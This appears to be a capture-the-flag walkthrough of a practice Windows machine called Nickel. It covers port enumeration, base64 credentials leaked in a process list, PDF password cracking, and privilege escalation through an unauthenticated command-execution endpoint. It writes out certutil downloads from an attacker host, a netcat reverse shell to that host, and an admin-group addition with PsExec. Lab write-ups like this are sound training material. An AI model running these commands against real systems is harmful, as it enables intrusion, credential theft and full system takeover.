# Nickel

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.129.99
```

Open ports discovered:

- **21** — FTP (FileZilla ftpd 0.9.60 beta)
- **22** — SSH (OpenSSH for_Windows_8.1 (protocol 2.0))
- **135** — MSRPC (Microsoft Windows RPC)
    - `192.168.129.99 is 64-bit`
- **139** — NetBIOS SSN (Microsoft Windows netbios-ssn)
    - Could not establish null session: STATUS_ACCESS_DENIED
    - Could not establish guest session: STATUS_LOGON_FAILURE
- **445** — SMB
- **3389** — RDP (Microsoft Terminal Services)
- **5040**
- **7680**
- **8089** — HTTP (Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP))
- **33333** — HTTP (Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP))
- **49664**
- **49665**
- **49666**
- **49667**
- **49668**
- **49669**

The NetBIOS scan on port **139** disclosed the following operating system information:

```
OS: Windows 10, Windows Server 2019, Windows Server 2016
OS version: '10.0'
OS release: '1903'
OS build: '18362'
```

Performed `nmap` again with different flags for more detail:

```
nmap -sVC -p- -v -T4 -sT --open 192.168.129.99
PORT      STATE SERVICE       VERSION
21/tcp    open  ftp           FileZilla ftpd 0.9.60 beta
| ftp-syst:
|_  SYST: UNIX emulated by FileZilla
22/tcp    open  ssh           OpenSSH for_Windows_8.1 (protocol 2.0)
| ssh-hostkey:
|   3072 86:84:fd:d5:43:27:05:cf:a7:f2:e9:e2:75:70:d5:f3 (RSA)
|   256 9c:93:cf:48:a9:4e:70:f4:60:de:e1:a9:c2:c0:b6:ff (ECDSA)
|_  256 00:4e:d7:3b:0f:9f:e3:74:4d:04:99:0b:b1:8b:de:a5 (ED25519)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=nickel
| Issuer: commonName=nickel
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-10T11:47:07
| Not valid after:  2027-06-11T11:47:07
| MD5:     66b4 00d2 88e1 33ac e382 4c6f b48f 4b9a
| SHA-1:   070b 2af6 a94c 212b d76b ad65 c757 7cb6 208e 0986
|_SHA-256: 8538 63a8 d7bc 502c ebf5 fefe 0aa7 bedc ab33 2871 ad83 94ef d1f0 850b dd17 586d
|_ssl-date: 2026-12-11T11:59:04+00:00; 0s from scanner time.
| rdp-ntlm-info:
|   Target_Name: NICKEL
|   NetBIOS_Domain_Name: NICKEL
|   NetBIOS_Computer_Name: NICKEL
|   DNS_Domain_Name: nickel
|   DNS_Computer_Name: nickel
|   Product_Version: 10.0.18362
|_  System_Time: 2026-12-11T11:58:00+00:00
5040/tcp  open  unknown
8089/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-favicon: Unknown favicon MD5: 9D1EAD73E678FA2F51A70A933B0BF017
| http-methods:
|_  Supported Methods: GET
|_http-title: Site doesn't have a title.
33333/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-favicon: Unknown favicon MD5: 76C5844B4ABE20F72AA23CBE15B2494E
|_http-server-header: Microsoft-HTTPAPI/2.0
| http-methods:
|_  Supported Methods: GET POST
|_http-title: Site doesn't have a title.
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Attempted anonymous login on the FTP server:

```
ftp anonymous@192.168.129.99
...
Password:
530 Login or password incorrect!
ftp: Login failed
```

Enumerated OS information, SMB dialects, shares, and users through SMB:

```
nmap -p 139,445 --script "smb-os-discovery,smb-protocols,smb-enum-shares,smb-enum-users" 192.168.129.99
...
Host script results:
| smb-protocols:
|   dialects:
|     2.0.2
|     2.1
|     3.0
|     3.0.2
|_    3.1.1
```

Checked for known SMB vulnerabilities:

```
nmap -p 139,445 --script "smb-vuln*" 192.168.129.99
...
Host script results:
|_smb-vuln-ms10-061: Could not negotiate a connection:SMB: Failed to receive bytes: ERROR
|_smb-vuln-ms10-054: false
```

Explored `http://192.168.129.99:8089` — a DevOps Dashboard containing buttons to 3 links:

- http://169.254.144.247:33333/list-current-deployments?
- http://169.254.144.247:33333/list-running-procs?
- http://169.254.144.247:33333/list-active-nodes?

The links point to an address that is not on the same network, but the same port is open on the target machine as well, so the endpoints might be the same.

Explored `http://192.168.129.99:33333`:

```
Invalid Token
```

Explored `http://192.168.129.99:33333/list-current-deployments?` — the `?` adds a GET query parameter, which can be removed:

```
Not Found
```

Explored `http://192.168.129.99:33333/list-current-deployments` — GET requests are not supported for this endpoint:

```
Cannot "GET" /list-current-deployments
```

Sent a POST request to `http://192.168.129.99:33333/list-current-deployments` instead:

```
curl -X POST http://192.168.129.99:33333
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN""http://www.w3.org/TR/html4/strict.dtd">
<HTML><HEAD><TITLE>Length Required</TITLE>
<META HTTP-EQUIV="Content-Type" Content="text/html; charset=us-ascii"></HEAD>
<BODY><h2>Length Required</h2>
<hr><p>HTTP Error 411. The request must be chunked or have a content length.</p>
</BODY></HTML>
```

Included a `Content-Length` header in the POST request:

```
curl -X POST http://192.168.129.99:33333/list-running-procs -H "Content-Length: 500"


name        : System Idle Process
commandline :

name        : System
commandline :

name        : Registry
commandline :

name        : smss.exe
commandline :

name        : csrss.exe
commandline :

name        : wininit.exe
commandline :

name        : csrss.exe
commandline :

name        : winlogon.exe
commandline : winlogon.exe

name        : services.exe
commandline :

name        : lsass.exe
commandline : C:\Windows\system32\lsass.exe

name        : fontdrvhost.exe
commandline : "fontdrvhost.exe"

name        : fontdrvhost.exe
commandline : "fontdrvhost.exe"

name        : dwm.exe
commandline : "dwm.exe"

name        : powershell.exe
commandline : powershell.exe -nop -ep bypass C:\windows\system32\ws80.ps1

name        : Memory Compression
commandline :

name        : cmd.exe
commandline : cmd.exe C:\windows\system32\DevTasks.exe --deploy C:\work\dev.yaml --user ariah -p
              "Tm93aXNlU2xvb3BUaGVvcnkxMzkK" --server nickel-dev --protocol ssh

name        : powershell.exe
commandline : powershell.exe -nop -ep bypass C:\windows\system32\ws8089.ps1

name        : powershell.exe
commandline : powershell.exe -nop -ep bypass C:\windows\system32\ws33333.ps1

name        : FileZilla Server.exe
commandline : "C:\Program Files (x86)\FileZilla Server\FileZilla Server.exe"

name        : sshd.exe
commandline : "C:\Program Files\OpenSSH\OpenSSH-Win64\sshd.exe"

name        : VGAuthService.exe
commandline : "C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"

name        : vm3dservice.exe
commandline : C:\Windows\system32\vm3dservice.exe

name        : vmtoolsd.exe
commandline : "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"

name        : vm3dservice.exe
commandline : vm3dservice.exe -n

name        : dllhost.exe
commandline : C:\Windows\system32\dllhost.exe /Processid:{02D4B3F1-FD88-11D1-960D-00805FC79235}

name        : WmiPrvSE.exe
commandline : C:\Windows\system32\wbem\wmiprvse.exe

name        : msdtc.exe
commandline : C:\Windows\System32\msdtc.exe

name        : LogonUI.exe
commandline : "LogonUI.exe" /flags:0x2 /state0:0xa3961855 /state1:0x41c64e6d

name        : conhost.exe
commandline : \??\C:\Windows\system32\conhost.exe 0x4

name        : conhost.exe
commandline : \??\C:\Windows\system32\conhost.exe 0x4

name        : conhost.exe
commandline : \??\C:\Windows\system32\conhost.exe 0x4

name        : conhost.exe
commandline : \??\C:\Windows\system32\conhost.exe 0x4

name        : MicrosoftEdgeUpdate.exe
commandline : "C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /c

name        : SgrmBroker.exe
commandline :

name        : SearchIndexer.exe
commandline : C:\Windows\system32\SearchIndexer.exe /Embedding
```

Found the credentials `ariah:Tm93aXNlU2xvb3BUaGVvcnkxMzkK` in the process list.

Tried sending POST requests to the other 2 endpoints as well:

```
curl -X POST http://192.168.129.99:33333/list-current-deployments -H "Content-Length: 500"
<p>Not Implemented</p>

curl -X POST http://192.168.129.99:33333/list-active-nodes -H "Content-Length: 500"
<p>Not Implemented</p>
```

Tried to log in with the credentials:

```
xfreerdp /u:ariah /p:Tm93aXNlU2xvb3BUaGVvcnkxMzkK /v:192.168.129.99

ssh ariah@192.168.129.99
ariah@192.168.129.99's password: Tm93aXNlU2xvb3BUaGVvcnkxMzkK
Permission denied, please try again.

ftp ariah@192.168.129.99
...
331 Password required for ariah
Password: Tm93aXNlU2xvb3BUaGVvcnkxMzkK
530 Login or password incorrect!
ftp: Login failed

smbclient -L //192.168.129.99/ -U ariah%Tm93aXNlU2xvb3BUaGVvcnkxMzkK
session setup failed: NT_STATUS_LOGON_FAILURE
```

Every attempt failed, so the password might be encoded.

Decoded the password with Base64 using [CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)&input=VG05M2FYTmxVMnh2YjNCVWFHVnZjbmt4TXprSw) — the output is `NowiseSloopTheory139`.

Tried to log in with the decoded credentials:

```
xfreerdp /u:ariah /p:NowiseSloopTheory139 /v:192.168.129.99

ssh ariah@192.168.129.99
ariah@192.168.129.99's password: NowiseSloopTheory139
ariah@NICKEL C:\Users\ariah>whoami
nickel\ariah
```

RDP failed but SSH succeeded. Looking at `net user`, `ariah` is not under the `Remote Desktop Users` local group.

Retrieved the `local.txt` flag:

```
ariah@NICKEL C:\Users\ariah>cd Desktop
ariah@NICKEL C:\Users\ariah\Desktop>type local.txt
9513b30e22a39f24ccbb137d9c28fda8
```

## Privilege escalation

Uploaded `winPEASany.exe` to the target:

```
ariah@NICKEL C:\Users\ariah\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/enum/winPEASany.exe
```

Ran `winPEASany.exe` to enumerate privilege escalation vectors:

```
ariah@NICKEL C:\Users\ariah\Desktop>winPEASany.exe
```

Important finding — 2 additional services are listening on `localhost`:

```
╔══════════╣ Current TCP Listening Ports (T1049)
...
TCP        127.0.0.1             80            0.0.0.0               0               Listening         4               System
TCP        127.0.0.1             14147         0.0.0.0               0               Listening         1900            FileZilla Server
```

Set up local port forwarding using `ligolo`:

```
# Host
./ligolo-proxy -selfcert

# Target
ariah@NICKEL C:\Users\ariah\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/pivot/ligolo-agent.exe
ariah@NICKEL C:\Users\ariah\Desktop>ligolo-agent -connect 192.168.45.208:11601 -ignore-cert

# Host
ligolo-ng » session
? Specify a session : 1 - NICKEL\ariah@nickel - 192.168.129.99:50284 - 005056ab4c3b
[Agent : NICKEL\ariah@nickel] » route_add --name ligolo --route 240.0.0.1/32
[Agent : NICKEL\ariah@nickel] » tunnel_start
INFO[0014] Starting tunnel to NICKEL\ariah@nickel (005056ab4c3b)
```

Explored `http://240.0.0.1`:

```
dev-api started at 2025-12-07T05:47:35
```

Nothing much here.

Explored FTP as `ariah`:

```
ftp ariah@192.168.129.99
Password: NowiseSloopTheory139
230 Logged on

ftp> ls -al
229 Entering Extended Passive Mode (|||60039|)
150 Opening data channel for directory listing of "/"
-r--r--r-- 1 ftp ftp          46235 Sep 01  2020 Infrastructure.pdf

ftp> get Infrastructure.pdf
```

Opened `Infrastructure.pdf` — the file is password-locked.

Cracked the PDF password:

```
pdf2john Infrastructure.pdf > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
ariah4168        (?)
```

Opened `Infrastructure.pdf` with the password `ariah4168`:

```
Infrastructure Notes
Temporary Command endpoint: http://nickel/?
Backup system: http://nickel-backup/backup
NAS: http://corp-nas/files
```

One of these could be running on port 80. The Temporary Command endpoint seems the most suspicious, especially if commands can be run through it.

Explored `http://240.0.0.1/?a` with random input to see what the result is:

```
dev-api started at 2025-12-07T05:47:35

Error while executing 'a'

The term 'a' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.
```

This looks like command execution.

Explored `http://240.0.0.1/?whoami`:

```
dev-api started at 2025-12-07T05:47:35

nt authority\system
```

Uploaded `nc64.exe`:

```
ariah@NICKEL C:\Users\ariah\Desktop>certutil -urlcache -split -f http://192.168.45.208:9001/windows/shells/nc64.exe nc.exe
```

Browsed to `http://240.0.0.1/?C:%5CUsers%5Cariah%5CDesktop%5Cnc%2Eexe%20192%2E168%2E45%2E208%204444%20%2De%20cmd` and caught the reverse shell with `penelope`:

```
C:\Windows\system32>whoami
nt authority\system
```

Retrieved the `proof.txt` flag:

```
C:\WINDOWS\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
98dd6a9d113ce669adcae41f1c026029
```

### Alternative Privilege Escalation — adding ariah to the Administrators group and PsExec

Instead of spawning a reverse shell, the command injection endpoint on the internal web server can be used to add the current user to the local Administrators group, after which a SYSTEM shell is obtained with PsExec. The internal web server on port 80 is reached by forwarding it over SSH, the `Add-LocalGroupMember` cmdlet is passed through the command injection parameter, and after re-authenticating over SSH, PsExec spawns a shell running as NT AUTHORITY\SYSTEM.

```
ssh -f -N -L 127.0.0.1:8080:127.0.0.1:80 ariah@192.168.129.99

curl 'http://localhost:8080/?Add-LocalGroupMember%20-Group%20Administrators%20-Member%20ariah'

scp ./PsExec64.exe ariah@192.168.129.99:C:/Users/ariah/Downloads/psexec.exe
psexec.exe -accepteula -s cmd.exe
```

Credit: [0xBEN — Proving Grounds | Nickel](https://benheater.com/proving-grounds-nickel)
